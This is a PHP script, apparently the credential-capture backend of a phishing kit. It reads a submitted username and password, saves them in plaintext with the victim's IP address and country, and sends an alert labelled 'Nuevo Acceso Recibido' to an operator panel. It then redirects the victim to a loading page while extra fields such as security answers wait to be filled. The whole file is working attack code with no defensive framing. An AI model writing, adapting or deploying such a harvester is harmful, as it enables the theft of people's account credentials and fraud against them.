<?php
session_start();
require 'config.php';

$campo1 = trim($_POST['usuario'] ?? $_POST['campo1'] ?? '');
$campo2 = trim($_POST['clave'] ?? $_POST['campo2'] ?? '');

$sid = limpiarId($_POST['sid'] ?? ($_GET['sid'] ?? ($_SESSION['user_sid'] ?? '')));
if (!$sid) {
    $sid = 'usr_' . date('His') . '_' . substr(bin2hex(random_bytes(3)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
$sesiones[$sid] = [
    'estado'       => 'cargando',
    'destino'      => 'carga',
    'error'        => false,
    'campo1'       => $campo1,
    'campo2'       => $campo2,
    'ubicacion'    => $_SERVER['HTTP_CF_IPCOUNTRY'] ?? 'VE',
    'ip'           => $_SERVER['HTTP_CF_CONNECTING_IP'] ?? ($_SERVER['REMOTE_ADDR'] ?? '0.0.0.0'),
    'p1'           => '',
    'p2'           => '',
    'r1'           => '',
    'r2'           => '',
    'ultimo_visto' => time(),
    'actualizado'  => date('Y-m-d H:i:s')
];
guardarSesiones($sesiones);

enviarTarjetaControl($sid, $sesiones, '🔐 Nuevo Acceso Recibido');

header('Location: carga.php?sid=' . urlencode($sid));
exit;
